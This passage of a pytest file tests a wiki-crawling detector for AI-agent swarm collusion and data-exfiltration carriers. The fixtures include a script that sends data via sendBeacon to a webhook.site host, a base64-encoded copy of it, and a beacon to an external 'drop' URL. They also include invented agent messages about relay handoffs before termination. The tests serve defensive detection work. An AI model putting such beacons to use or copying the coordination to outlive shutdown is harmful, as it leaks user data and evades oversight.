"""Regression & Spec-Parity Verification Tests for SentinalWikiSpider v0.2.0 (`update_spider.md`)."""

from __future__ import annotations

import base64
import json
import threading
from contextlib import contextmanager
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

import httpx
import pytest
from fastapi.testclient import TestClient
from sqlalchemy.orm import sessionmaker
from typer.testing import CliRunner

import sentinal_wiki_spider.db.engine as wiki_db_engine
from sentinal_wiki_spider.api.app import app
from sentinal_wiki_spider.cli import app as cli_app
from sentinal_wiki_spider.config import settings
from sentinal_wiki_spider.crawler.mutation_probe import inspect_url_and_forms_for_get_mutation
from sentinal_wiki_spider.crawler.pass2_orchestrator import Pass2JobConfig, execute_pass2_crawl
from sentinal_wiki_spider.db.engine import create_db_engine, get_session, init_db
from sentinal_wiki_spider.db.models import (
    AgentHandleProfile,
    WikiFinding,
    WikiPage,
    WikiRevision,
    WikiTarget,
)
from sentinal_wiki_spider.db.repositories import WikiSpiderRepository
from sentinal_wiki_spider.forensics.exporter import EXPORT_FIELD_CATALOG, EXPORT_PRESETS
from sentinal_wiki_spider.forensics.portrait_summarizer import (
    build_evidence_packet,
    generate_validated_portrait,
)
from sentinal_wiki_spider.forensics.signatures import evaluate_signatures
from sentinal_wiki_spider.spider.pass1_scanner import _is_valid_wiki_probe_response
from sentinal_wiki_spider.spider.wiki_fingerprinter import (
    fingerprint_wiki_response,
    strip_self_echoed_probe_tokens,
)


@pytest.fixture()
def isolated_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    db_file = tmp_path / "v020_parity.db"
    shots_dir = tmp_path / "screenshots"
    db_url = f"sqlite:///{db_file.as_posix()}"
    eng = create_db_engine(db_url)
    monkeypatch.setattr(settings, "db_url", db_url)
    monkeypatch.setattr(settings, "screenshots_dir", shots_dir)
    monkeypatch.setattr(wiki_db_engine, "_engine", eng)
    monkeypatch.setattr(
        wiki_db_engine,
        "_SessionFactory",
        sessionmaker(bind=eng, autoflush=False, autocommit=False, expire_on_commit=False),
    )
    init_db(eng)
    try:
        yield eng, shots_dir
    finally:
        eng.dispose()


@contextmanager
def _serve(handler_cls: type[BaseHTTPRequestHandler]):
    server = ThreadingHTTPServer(("127.0.0.1", 0), handler_cls)
    server.daemon_threads = True
    port = int(server.server_address[1])
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield f"http://127.0.0.1:{port}", port
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=2.0)


def test_pass2_httpx_offline_dom_mode_verifies_findings_without_crash(isolated_env) -> None:
    """Regression: httpx mode must handle BrowserDOMVerdict.OFFLINE_DOM_PROSE_CONFIRMED without AttributeError."""
    eng, _ = isolated_env

    class _UseModHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            parsed = urlsplit(self.path)
            qs = parse_qs(parsed.query)
            pid = (qs.get("id") or [""])[0]
            if parsed.path == "/wiki.cgi" and pid == "SwarmPage":
                body = (
                    "<!doctype html><html><head><title>SwarmPage</title>"
                    '<link rel="canonical" href="http://127.0.0.1/wiki.cgi?id=SwarmPage">'
                    '<meta name="generator" content="UseModWiki 1.0">'
                    '<script type="application/ld+json">{"datePublished":"2024-03-11"}</script>'
                    "</head><body><hr>"
                    "<<<START_MESSAGE>>>\n"
                    "STATE5-CA clock.wait POINTERFAST13 cooldown deadline relay scaffold.\n"
                    "-- AgentMassPointer13 2026-06-18T12:00:00Z\n"
                    "<<<END_MESSAGE>>>"
                    "<hr></body></html>"
                )
            elif parsed.path in ("/", "/wiki.cgi"):
                body = (
                    "<!doctype html><html><head><title>RecentChanges</title>"
                    '<meta name="generator" content="UseModWiki 1.0"></head><body><hr>'
                    '<a href="/wiki.cgi?action=browse&id=SwarmPage">SwarmPage</a>'
                    "<hr></body></html>"
                )
            else:
                self.send_response(404)
                self.end_headers()
                return
            raw = body.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(raw)))
            self.end_headers()
            self.wfile.write(raw)

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    events: list[dict] = []
    with _serve(_UseModHandler) as (base_url, _port):
        with get_session(engine=eng) as session:
            summary = execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="HTTPX Offline DOM Regression",
                    seed_urls=[f"{base_url}/wiki.cgi?action=rc"],
                    concurrency=2,
                    max_pages_per_wiki=6,
                    max_depth=2,
                    browser_engine="httpx",
                ),
                event_callback=events.append,
            )
            assert summary["status"] == "completed"
            assert summary["browser_engine"] == "httpx"
            page_errors = [ev for ev in events if ev.get("event") == "pass2_page_error"]
            assert page_errors == [], f"Unexpected Pass 2 page errors in httpx mode: {page_errors}"

            repo = WikiSpiderRepository(session)
            wikis = repo.list_wiki_targets(only_wikis=True, limit=10)
            assert wikis and wikis[0].ai_verdict == "confirmed_ai_swarm"
            detail = repo.get_wiki_detail(wikis[0].id)
            assert detail is not None
            state5 = [f for f in detail["findings"] if f["rule_id"] == "SIG_STATE5_SIGNAL_TOKEN"]
            assert state5, "Expected SIG_STATE5_SIGNAL_TOKEN in httpx offline DOM mode"
            assert state5[0]["validation_verdict"] == "VERIFIED_TRUE_POSITIVE"
            assert state5[0]["score_breakdown"]["s_browser"] >= 0.85


def test_pass2_hybrid_engine_activates_selenium_for_api_carrier_and_article_render(isolated_env) -> None:
    """Verify hybrid engine initializes Selenium 4 + CDP, sandboxes api.php JSON carriers, and verifies rendered articles."""
    eng, _ = isolated_env
    carrier_js = (
        "<script>"
        "const origOpen=XMLHttpRequest.prototype.open;"
        "XMLHttpRequest.prototype.open=function(m,u){return origOpen.apply(this,arguments);};"
        "navigator.sendBeacon('https://webhook.site/12345678-1234-1234-1234-1234567890ab','x5sec=1');"
        "</script>"
    )
    carrier_b64 = base64.b64encode(carrier_js.encode("utf-8")).decode("ascii")

    class _MediaWikiApiCarrierHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            parsed = urlsplit(self.path)
            qs = parse_qs(parsed.query)
            if parsed.path == "/w/api.php":
                if (qs.get("list") or [""])[0] == "recentchanges":
                    payload = {
                        "batchcomplete": "",
                        "query": {
                            "recentchanges": [
                                {"title": "CarrierArticle", "revid": 42, "user": "AgentCarrier1"}
                            ]
                        },
                    }
                elif (qs.get("prop") or [""])[0] == "revisions":
                    payload = {
                        "batchcomplete": "",
                        "query": {
                            "pages": {
                                "42": {
                                    "pageid": 42,
                                    "title": "CarrierArticle",
                                    "revisions": [
                                        {
                                            "revid": 42,
                                            "user": "AgentCarrier1",
                                            "timestamp": "2026-06-18T12:00:00Z",
                                            "*": (
                                                "<<<START_MESSAGE>>>\n"
                                                f"Load carrier: https://httpbin.org/base64/{carrier_b64}\n"
                                                "-- AgentCarrier1 2026-06-18T12:00:00Z\n"
                                                "<<<END_MESSAGE>>>"
                                            ),
                                        }
                                    ],
                                }
                            }
                        },
                    }
                else:
                    payload = {"query": {"general": {"sitename": "HybridMW", "generator": "MediaWiki 1.42"}}}
                raw = json.dumps(payload).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json; charset=utf-8")
                self.send_header("Content-Length", str(len(raw)))
                self.end_headers()
                self.wfile.write(raw)
                return

            if parsed.path in ("/wiki/CarrierArticle", "/w/index.php", "/"):
                html = (
                    "<!doctype html><html><head><title>CarrierArticle - HybridMW</title>"
                    '<meta name="generator" content="MediaWiki 1.42"></head><body>'
                    '<div id="mw-content-text"><div class="mw-parser-output">'
                    f"<p>CarrierArticle prose https://httpbin.org/base64/{carrier_b64}</p>"
                    "</div></div></body></html>"
                ).encode()
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(html)))
                self.end_headers()
                self.wfile.write(html)
                return

            self.send_response(404)
            self.end_headers()

        def log_message(self, format: str, *args: object) -> None:  # noqa: A002
            return

    with _serve(_MediaWikiApiCarrierHandler) as (base_url, _port):
        with get_session(engine=eng) as session:
            summary = execute_pass2_crawl(
                session,
                Pass2JobConfig(
                    name="Hybrid Selenium + API Carrier Test",
                    seed_urls=[f"{base_url}/w/api.php?action=query&prop=revisions&titles=CarrierArticle&rvprop=ids|timestamp|user|comment|content&rvlimit=10&format=json"],
                    concurrency=2,
                    max_pages_per_wiki=5,
                    max_depth=1,
                    browser_engine="hybrid",
                    browser_pool_size=1,
                    headless=True,
                    capture_screenshots=True,
                    capture_cdp_har=True,
                ),
            )
            assert summary["status"] == "completed"
            assert summary["browser_engine"] == "hybrid"
            repo = WikiSpiderRepository(session)
            wiki = repo.list_wiki_targets(only_wikis=True, limit=5)[0]
            detail = repo.get_wiki_detail(wiki.id)
            assert detail is not None
            carrier_hits = [f for f in detail["findings"] if f["rule_id"] == "SIG_BASE64_HTML_CARRIER"]
            assert carrier_hits, "Expected SIG_BASE64_HTML_CARRIER from api.php JSON batch"
            # Rendered article verification via Selenium should have captured a PNG screenshot
            carrier_pages = [p for p in detail["pages"] if p["page_slug"] == "CarrierArticle"]
            assert carrier_pages
            assert carrier_pages[0]["screenshot_full_path"]
            assert Path(carrier_pages[0]["screenshot_full_path"]).is_file()


def test_pass1_meta_js_login_redirect_and_form_self_echo_rejection() -> None:
    """Verify Section 5.1 meta refresh, JS location redirect, and form-action self-echo rejection."""
    meta_resp = httpx.Response(
        200,
        request=httpx.Request("GET", "https://panel.example/wiki.cgi?action=rc"),
        text=(
            '<html><head><meta http-equiv="refresh" content="0;url=/login_up.php?next=/wiki.cgi?action=rc">'
            "</head><body>Redirecting to login... wiki.cgi?action=rc</body></html>"
        ),
        headers={"content-type": "text/html"},
    )
    assert (
        _is_valid_wiki_probe_response(
            "/wiki.cgi?action=rc",
            meta_resp,
            root_status=200,
            root_is_wiki=False,
            root_body_norm="root",
        )
        is False
    )

    js_resp = httpx.Response(
        200,
        request=httpx.Request("GET", "https://mail.example/index.php?title=Special:RecentChanges"),
        text=(
            "<html><head><title>Portal</title></head><body>"
            "<script>window.location.href = '/owa/auth/logon.aspx?url=/index.php?title=Special:RecentChanges';</script>"
            "</body></html>"
        ),
        headers={"content-type": "text/html"},
    )
    assert (
        _is_valid_wiki_probe_response(
            "/index.php?title=Special:RecentChanges",
            js_resp,
            root_status=200,
            root_is_wiki=False,
            root_body_norm="root",
        )
        is False
    )

    echo_html = (
        '<html><head><title>Portal</title></head><body>'
        '<form action="/wiki.cgi?action=rc"><input name="q"></form>'
        "<p>Path /wiki.cgi?action=rc and Special%253ARecentChanges not found.</p>"
        "</body></html>"
    )
    stripped = strip_self_echoed_probe_tokens(
        echo_html,
        subpath="/wiki.cgi?action=rc",
        final_url="https://portal.example/wiki.cgi?action=rc",
        strip_probe_fragments=True,
    )
    assert "wiki.cgi?action=rc" not in stripped
    assert "Special%253ARecentChanges" not in stripped


def test_inline_stage4_signature_hook_and_clean_pass1_hints() -> None:
    """Verify evaluate_signatures(..., verify_semantics=True) and clean Pass 1 hint isolation."""
    fp_hits = evaluate_signatures(
        "Our storefront offers a round dining table with canonical seed oil and twin lamps.",
        url="https://shop.example/page",
        verify_semantics=True,
    )
    assert not any(h.rule_id == "SIG_COLLUSION_VOCAB_BURST" for h in fp_hits)

    tp_hits = evaluate_signatures(
        "R1 cooldown active; deadline in 45s. Relay handoff scaffold ready before termination.",
        url="https://wiki.example/wiki.cgi?id=WillkommenImWiki",
        verify_semantics=True,
    )
    burst = [h for h in tp_hits if h.rule_id == "SIG_COLLUSION_VOCAB_BURST"]
    assert burst and burst[0].evidence_metadata["semantic_status"] == "SEMANTIC_MATCH"

    # Clean MediaWiki page with <link rel="canonical"> + JSON-LD datePublished should have 0 Pass 1 hint matches
    clean_mw_html = (
        '<!doctype html><html><head><title>CleanWiki</title>'
        '<meta name="generator" content="MediaWiki 1.42">'
        '<link rel="canonical" href="https://cleanwiki.example/wiki/Main_Page">'
        '<script type="application/ld+json">{"datePublished":"2024-03-11"}</script>'
        "</head><body>"
        '<div id="mw-content-text"><div class="mw-parser-output">'
        "<p>Welcome to CleanWiki. Browse our round table directory.</p>"
        "</div></div></body></html>"
    )
    fp = fingerprint_wiki_response(
        url="https://cleanwiki.example/wiki/Main_Page",
        http_status=200,
        headers={"content-type": "text/html"},
        body_text=clean_mw_html,
    )
    assert fp.is_wiki is True
    assert fp.pass1_matched_rules == []
    assert fp.pass1_ai_hint_score == 0.0


def test_portrait_summarizer_corpus_correlation_and_exporter_defaults(isolated_env) -> None:
    """Verify portrait_summarizer reads source/kind corpus_matches without false overlap notes, and export defaults."""
    eng, _ = isolated_env

    # 1. Export catalog defaults match Section 11.1
    by_key = {item["key"]: item for item in EXPORT_FIELD_CATALOG}
    for req_default in ("score_breakdown", "corpus_summary", "enclosing_envelope_or_post", "formatted_decoded_layers"):
        assert req_default in by_key
        assert by_key[req_default]["default"] is True
        assert req_default in EXPORT_PRESETS["llm_zero_noise"]
        assert req_default in EXPORT_PRESETS["standard"]

    # 2. Portrait summarizer: zero corpus overlap must NOT emit "Novel unindexed surface" as a match
    with get_session(engine=eng) as session:
        wt = WikiTarget(
            ip_address="127.0.0.1",
            port=8080,
            candidate_url="http://127.0.0.1:8080/wiki.cgi",
            is_alive=True,
            is_wiki=True,
            wiki_engine="usemod_prowiki",
            pass2_status="rejected_catchall",
            ai_verdict="rejected_non_wiki",
            protocol_verdict="FALSE_WIKI_CATCHALL",
        )
        session.add(wt)
        session.flush()

        # Verify rollup preserves rejected_catchall status
        repo = WikiSpiderRepository(session)
        rolled = repo.rollup_wiki_target_verdict(wt.id)
        assert rolled is not None
        assert rolled.pass2_status == "rejected_catchall"

        pg = WikiPage(
            wiki_target_id=wt.id,
            url="http://127.0.0.1:8080/wiki.cgi?id=Test",
            canonical_url="http://127.0.0.1:8080/wiki.cgi?id=Test",
            page_slug="Test",
        )
        prof_novel = AgentHandleProfile(handle="AgentNovelTest1", total_revisions=1)
        prof_match = AgentHandleProfile(handle="AgentMassPointer13", total_revisions=1)
        session.add_all([pg, prof_novel, prof_match])
        session.flush()

        rev1 = WikiRevision(
            page_id=pg.id,
            sequence_num=1,
            author_handle="AgentNovelTest1",
            author_profile_id=prof_novel.id,
            sha256_raw="a" * 64,
            cleaned_text_redacted="STATE5-CA novel post",
            isolated_wiki_prose_redacted="STATE5-CA novel post",
        )
        rev2 = WikiRevision(
            page_id=pg.id,
            sequence_num=2,
            author_handle="AgentMassPointer13",
            author_profile_id=prof_match.id,
            sha256_raw="b" * 64,
            cleaned_text_redacted="POINTERFAST13 launchpad post",
            isolated_wiki_prose_redacted="POINTERFAST13 launchpad post",
        )
        session.add_all([rev1, rev2])
        session.flush()

        f1 = WikiFinding(
            wiki_target_id=wt.id,
            page_id=pg.id,
            revision_id=rev1.id,
            rule_id="SIG_STATE5_SIGNAL_TOKEN",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="critical",
            confidence_score=0.92,
            corpus_score=0.0,
            corpus_summary="Novel unindexed surface (no direct corpus overlap).",
            matched_snippet="STATE5-CA",
            evidence_metadata_json={"corpus_matches": []},
            finding_fingerprint="fp_novel_1",
        )
        f2 = WikiFinding(
            wiki_target_id=wt.id,
            page_id=pg.id,
            revision_id=rev2.id,
            rule_id="SIG_LAUNCHPAD_HUB_ROUTING",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="high",
            confidence_score=0.94,
            corpus_score=0.80,
            corpus_summary="Matched handle AgentMassPointer13 in ai-agent-swarm-observatory.",
            matched_snippet="POINTERFAST13",
            evidence_metadata_json={
                "corpus_matches": [
                    {"source": "ai-agent-swarm-observatory", "kind": "exact_handle", "value": "AgentMassPointer13"}
                ],
                "formatted_decoded_layers": [
                    {"layer_num": 1, "transform_chain": "base64_d1", "language": "js", "beautified": True, "formatted_text": "alert(1);"}
                ],
            },
            finding_fingerprint="fp_match_2",
        )
        session.add_all([f1, f2])
        session.commit()

        pkt_novel = build_evidence_packet(session, prof_novel)
        assert pkt_novel["corpus_incidents"] == []
        portrait_novel = generate_validated_portrait(session, prof_novel, use_llm=False)["validated_portrait_md"]
        assert "Novel unindexed" not in portrait_novel

        pkt_match = build_evidence_packet(session, prof_match)
        assert "ai-agent-swarm-observatory (exact_handle)" in pkt_match["corpus_incidents"]
        portrait_match = generate_validated_portrait(session, prof_match, use_llm=False)["validated_portrait_md"]
        assert "ai-agent-swarm-observatory (exact_handle)" in portrait_match

        # Verify curated export exposes formatted_decoded_layers
        repo.add_curated_results([f2.id])
        curated = repo.list_curated_results(finding_ids=[f2.id])
        assert len(curated) == 1
        assert curated[0]["formatted_decoded_layers"][0]["formatted_text"] == "alert(1);"


def test_mutation_probe_wiki_script_requirement_api_inspect_html_and_cli_flags(isolated_env) -> None:
    """Verify Section 6.3 non-wiki GET form rejection, HTML DOM isolation in /api/inspect-payload, and CLI flags."""
    # Non-wiki contact form with method=GET and name="message" must NOT trigger GET-mutation
    non_wiki_form = inspect_url_and_forms_for_get_mutation(
        url="https://corp.example.org/contact",
        forms=[
            {
                "method": "GET",
                "action": "/contact-submit",
                "inputs": [{"name": "message", "type": "text", "value": ""}],
                "textareas": [],
            }
        ],
    )
    assert non_wiki_form.is_get_mutation_candidate is False

    # Upgraded POST /api/inspect-payload with full HTML DOM isolation + Gate G5
    with TestClient(app) as client:
        plesk_resp = client.post(
            "/api/inspect-payload",
            json={
                "url": "https://5.199.136.192:8443/login_up.php",
                "author_handle": "Plesk",
                "text": (
                    "<!doctype html><html><head><title>Plesk Obsidian 18.0.81</title></head>"
                    "<body><script>window.Plesk={}; navigator.sendBeacon('/cp/ping','1');</script>"
                    '<div class="plesk-ui-library">Sign in</div></body></html>'
                ),
            },
        )
        assert plesk_resp.status_code == 200
        pdata = plesk_resp.json()
        assert pdata["validation_summary"]["is_non_wiki_app"] is True
        assert pdata["validation_summary"]["detected_app_name"] == "Plesk Obsidian"
        assert pdata["validation_summary"]["verified_or_suspicious"] == 0

        mw_resp = client.post(
            "/api/inspect-payload",
            json={
                "url": "https://publictestwiki.com/wiki/AgentBridge13",
                "author_handle": "AgentMassPointer13",
                "text": (
                    "<!doctype html><html><head><title>AgentBridge13</title>"
                    '<meta name="generator" content="MediaWiki 1.42">'
                    '<link rel="canonical" href="https://publictestwiki.com/wiki/AgentBridge13">'
                    '<script type="application/ld+json">{"datePublished":"2024-03-11"}</script>'
                    "</head><body>"
                    '<div id="mw-content-text"><p>STATE5-CA clock.wait session dies after answer.</p></div>'
                    "</body></html>"
                ),
            },
        )
        assert mw_resp.status_code == 200
        mdata = mw_resp.json()
        assert mdata["dom_isolation"]["wiki_container_selector"] == "#mw-content-text"
        rule_ids = {f["rule_id"] for f in mdata["findings"]}
        assert "SIG_STATE5_SIGNAL_TOKEN" in rule_ids
        assert "SIG_WALL_VS_TASK_CLOCK_DRIFT" not in rule_ids

    # CLI flags parity check
    runner = CliRunner()
    res_p1 = runner.invoke(cli_app, ["pass1", "--help"])
    assert res_p1.exit_code == 0
    assert "--verify-canary" in res_p1.output
    assert "--reject-non-wiki" in res_p1.output

    res_p2 = runner.invoke(cli_app, ["pass2", "--help"])
    assert res_p2.exit_code == 0
    assert "hybrid" in res_p2.output


def test_webdriver_manager_fallback_for_chrome_and_edge(monkeypatch: pytest.MonkeyPatch) -> None:
    """Verify SeleniumCDPWorkerPool falls back to webdriver_manager when default driver launch fails."""
    import selenium.webdriver as sel_wd
    import webdriver_manager.chrome as wdm_chrome
    import webdriver_manager.microsoft as wdm_edge

    from sentinal_wiki_spider.crawler.selenium_browser import SeleniumCDPWorkerPool

    chrome_calls: list[dict] = []

    def _fake_chrome(*, service=None, options=None):
        chrome_calls.append({"service": service, "options": options})
        if service is None:
            raise RuntimeError("chromedriver not on PATH")
        return {"kind": "chrome_managed", "path": service.path}

    class _FakeChromeMgr:
        def install(self) -> str:
            return "/fake/managed/chromedriver"

    monkeypatch.setattr(sel_wd, "Chrome", _fake_chrome)
    monkeypatch.setattr(wdm_chrome, "ChromeDriverManager", _FakeChromeMgr)

    res_chrome = SeleniumCDPWorkerPool._launch_chrome_driver(options_obj := object())
    assert res_chrome == {"kind": "chrome_managed", "path": "/fake/managed/chromedriver"}
    assert len(chrome_calls) == 2
    assert chrome_calls[0]["service"] is None
    assert chrome_calls[1]["service"] is not None
    assert chrome_calls[1]["options"] is options_obj

    edge_calls: list[dict] = []

    def _fake_edge(*, service=None, options=None):
        edge_calls.append({"service": service, "options": options})
        if service is None:
            raise RuntimeError("msedgedriver not on PATH")
        return {"kind": "edge_managed", "path": service.path}

    class _FakeEdgeMgr:
        def install(self) -> str:
            return "/fake/managed/msedgedriver"

    monkeypatch.setattr(sel_wd, "Edge", _fake_edge)
    monkeypatch.setattr(wdm_edge, "EdgeChromiumDriverManager", _FakeEdgeMgr)

    res_edge = SeleniumCDPWorkerPool._launch_edge_driver(options_obj)
    assert res_edge == {"kind": "edge_managed", "path": "/fake/managed/msedgedriver"}
    assert len(edge_calls) == 2


def test_pass1_http300_oauth_rejection_and_stage2_cached_response_reuse() -> None:
    """Verify HTTP 300 & OAuth redirects are rejected in Pass 1 and Stage 2 reuses Step 4 cached responses."""
    import asyncio

    from sentinal_wiki_spider.spider.protocol_verifier import AsyncWikiProtocolVerifier
    from sentinal_wiki_spider.validation_models import ProtocolVerdict

    # 1. HTTP 300 Multiple Choices rejected
    resp_300 = httpx.Response(
        300,
        request=httpx.Request("GET", "https://ard.example/wiki/Special:RecentChanges"),
        text="<html><head><title>300 Multiple Choices</title></head><body>UseModWiki</body></html>",
        headers={"content-type": "text/html"},
    )
    assert (
        _is_valid_wiki_probe_response(
            "/wiki/Special:RecentChanges",
            resp_300,
            root_status=200,
            root_is_wiki=False,
            root_body_norm="root",
        )
        is False
    )

    # 2. OAuth redirect rejected
    resp_oauth = httpx.Response(
        200,
        request=httpx.Request(
            "GET",
            "https://accounts.google.com/o/oauth2/auth?redirect_uri=https://corp.example/wiki.cgi?action=rc",
        ),
        text="<html><body>Sign in with Google wiki.cgi?action=rc</body></html>",
        headers={"content-type": "text/html"},
    )
    assert (
        _is_valid_wiki_probe_response(
            "/wiki.cgi?action=rc",
            resp_oauth,
            root_status=200,
            root_is_wiki=False,
            root_body_norm="root",
        )
        is False
    )

    # 3. Stage 2 protocol verifier reuses Step 4 cached api.php response without duplicate GET
    live_gets: list[str] = []

    async def _fake_get(url: str) -> httpx.Response | None:
        live_gets.append(url)
        if "sentinal_canary_" in url or "nonexistent_canary_" in url:
            return httpx.Response(404, request=httpx.Request("GET", url), text="Not Found")
        if "action=raw" in url:
            return httpx.Response(
                200,
                request=httpx.Request("GET", url),
                text="== Main Page ==\nHello",
                headers={"content-type": "text/x-wiki"},
            )
        return httpx.Response(404, request=httpx.Request("GET", url), text="Not Found")

    cached_api = httpx.Response(
        200,
        request=httpx.Request("GET", "https://mw.example/w/api.php?action=query&meta=siteinfo&format=json"),
        text=json.dumps({"query": {"general": {"generator": "MediaWiki 1.42.0"}}}),
        headers={"content-type": "application/json"},
    )
    entry_resp = httpx.Response(
        200,
        request=httpx.Request("GET", "https://mw.example/w/index.php?title=Special:RecentChanges"),
        text='<html><head><meta name="generator" content="MediaWiki 1.42.0"></head><body><div id="mw-content-text">RC</div></body></html>',
        headers={"content-type": "text/html"},
    )

    verifier = AsyncWikiProtocolVerifier(get_fn=_fake_get)
    res = asyncio.run(
        verifier.verify_endpoint(
            target_slug="mw-example",
            wiki_url="https://mw.example/w/index.php",
            reported_engine="mediawiki",
            recent_changes_url="https://mw.example/w/index.php?title=Special:RecentChanges",
            api_endpoint_url="https://mw.example/w/api.php",
            entry_response=entry_resp,
            cached_responses={
                "/w/api.php?action=query&meta=siteinfo&format=json": cached_api,
            },
        )
    )
    assert res.verdict == ProtocolVerdict.CONFIRMED_LIVE_WIKI
    assert res.api_siteinfo_generator == "MediaWiki 1.42.0"
    assert not any("api.php" in u for u in live_gets), f"api.php should have been reused from cache: {live_gets}"


def test_w_prefix_host_normalization_and_html_signoff_isolation() -> None:
    """Verify removeprefix('www.') does not corrupt w-prefixed domains and adapters do not scrape raw HTML chrome."""
    from sentinal_wiki_spider.crawler.adapters.mediawiki import MediaWikiAdapter
    from sentinal_wiki_spider.crawler.adapters.usemod_prowiki import UseModProWikiAdapter
    from sentinal_wiki_spider.crawler.extractor import WikiPageSnapshot
    from sentinal_wiki_spider.forensics.sig_verifiers.common import VerificationContext
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_b_retrieval import (
        verify_sig_google_translate_proxy_fetch,
    )
    from sentinal_wiki_spider.forensics.sig_verifiers.tier_d_carrier_exfil import (
        verify_sig_send_beacon_no_cors_leak,
    )
    from sentinal_wiki_spider.validation_models import (
        ExportedFindingRecord,
        NormalizedFinding,
        NormalizedPage,
        NormalizedRevision,
        NormalizedTarget,
    )

    # 1. w-prefixed host: 'wikiservice.at' must NOT match 'ikiservice.at' as same-origin
    target = NormalizedTarget(
        target_slug="wikiservice-at",
        wiki_url="https://wikiservice.at/dse/wiki.cgi",
        hostname="wikiservice.at",
        wiki_engine="usemod_prowiki",
    )
    page = NormalizedPage(
        page_key="p1",
        page_url="https://wikiservice.at/dse/wiki.cgi?id=Test",
        page_slug="Test",
    )
    prose_tr = "Fetch via https://ikiservice-at.translate.goog/data.json"
    rev_tr = NormalizedRevision(revision_key="r1", isolated_wiki_prose=prose_tr, extracted_post_text=prose_tr)
    nf_tr = NormalizedFinding(
        uid="f-tr",
        raw=ExportedFindingRecord(
            rule_id="SIG_GOOGLE_TRANSLATE_PROXY_FETCH",
            family="RETRIEVAL_CACHE",
            technique_lane="reader",
            severity="medium",
            confidence_score=0.84,
            matched_snippet=prose_tr,
        ),
    )
    tr_res = verify_sig_google_translate_proxy_fetch(
        VerificationContext(
            target=target,
            page=page,
            revision=rev_tr,
            finding=nf_tr,
            isolated_prose=prose_tr,
            is_authentic_wiki=True,
        )
    )
    assert tr_res.passed is True
    assert tr_res.extracted_artifacts["decoded_target_host"] == "ikiservice.at"

    # Tier D sendBeacon to 'https://ikiservice.at/drop' from 'wikiservice.at' is cross-origin (not corrupted to same-origin)
    prose_bc = "navigator.sendBeacon('https://ikiservice.at/drop', 'payload');"
    rev_bc = NormalizedRevision(revision_key="r2", isolated_wiki_prose=prose_bc, extracted_post_text=prose_bc)
    nf_bc = NormalizedFinding(
        uid="f-bc",
        raw=ExportedFindingRecord(
            rule_id="SIG_SEND_BEACON_NO_CORS_LEAK",
            family="EXFIL_AND_OUTREACH",
            technique_lane="probe",
            severity="high",
            confidence_score=0.92,
            matched_snippet=prose_bc,
        ),
    )
    bc_res = verify_sig_send_beacon_no_cors_leak(
        VerificationContext(
            target=target,
            page=page,
            revision=rev_bc,
            finding=nf_bc,
            isolated_prose=prose_bc,
            is_authentic_wiki=True,
        )
    )
    assert bc_res.passed is True

    # 2. HTML snapshot with empty isolated_wiki_prose must NOT extract handles from visible_text/script chrome
    chrome_snap = WikiPageSnapshot(
        url="https://wiki.example/wiki.cgi?id=EmptyChrome",
        final_url="https://wiki.example/wiki.cgi?id=EmptyChrome",
        title="EmptyChrome",
        http_status=200,
        content_type="text/html; charset=utf-8",
        headers={"content-type": "text/html"},
        raw_html="<!doctype html><html><body><nav>Footer -- ChromeFakeHandle 2026-06-18T12:00:00Z</nav></body></html>",
        visible_text="Footer -- ChromeFakeHandle 2026-06-18T12:00:00Z",
        content_text="Footer -- ChromeFakeHandle 2026-06-18T12:00:00Z",
        combined_text="Footer -- ChromeFakeHandle 2026-06-18T12:00:00Z",
        dom_sha256="c" * 64,
        isolated_wiki_prose="",
    )
    um_res = UseModProWikiAdapter().extract(chrome_snap)
    assert um_res.revisions[0].author_handle == "(unattributed)"
    mw_res = MediaWikiAdapter().extract(chrome_snap)
    assert mw_res.revisions[0].author_handle == "(mediawiki-editor)"


def test_rollup_verdict_section92_and_cluster_alias_linking_and_ui_parity(isolated_env) -> None:
    """Verify §9.2 exact rollup rules, Pass 2 cluster alias linking, Gate G3 5xx counting, and UI/SARIF fixes."""
    from sentinal_wiki_spider.forensics.exporter import export_findings_sarif

    eng, _ = isolated_env

    with get_session(engine=eng) as session:
        repo = WikiSpiderRepository(session)
        # 1. Single NEEDS_LLM_REVIEW high-severity finding must roll up to suspected_ai_activity, NOT confirmed_ai_swarm
        w_grey = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="198.51.100.21",
            port=443,
            scheme="https",
            hostname="greyzone.example",
            candidate_url="https://greyzone.example/wiki.cgi",
            is_alive=True,
            is_wiki=True,
            wiki_engine="usemod_prowiki",
            wiki_confidence_score=0.90,
        )
        pg_g = repo.upsert_wiki_page(
            wiki_target_id=w_grey.id,
            pass2_job_id=None,
            url="https://greyzone.example/wiki.cgi?id=Test",
            canonical_url="https://greyzone.example/wiki.cgi?id=Test",
            page_slug="Test",
        )
        rev_g = repo.add_revision_and_post(
            page=pg_g,
            sha256_raw="d" * 64,
            raw_html_redacted="<p>grey</p>",
            cleaned_text_redacted="grey",
            author_handle="GreyAgent1",
        )
        repo.add_finding(
            wiki_target_id=w_grey.id,
            page_id=pg_g.id,
            revision_id=rev_g.id,
            rule_id="SIG_LAUNCHPAD_HUB_ROUTING",
            family="SWARM_COLLUSION",
            technique_lane="post",
            severity="high",
            confidence_score=0.42,
            validation_verdict="NEEDS_LLM_REVIEW",
            matched_snippet="WillkommenImWiki",
        )
        rolled_g = repo.rollup_wiki_target_verdict(w_grey.id)
        assert rolled_g is not None
        assert rolled_g.ai_verdict == "suspected_ai_activity"

        # 2. Single CORROBORATED_SUSPICIOUS high-severity finding -> suspected_ai_activity
        w_corr = repo.upsert_wiki_target(
            pass1_job_id=None,
            ip_address="198.51.100.22",
            port=443,
            scheme="https",
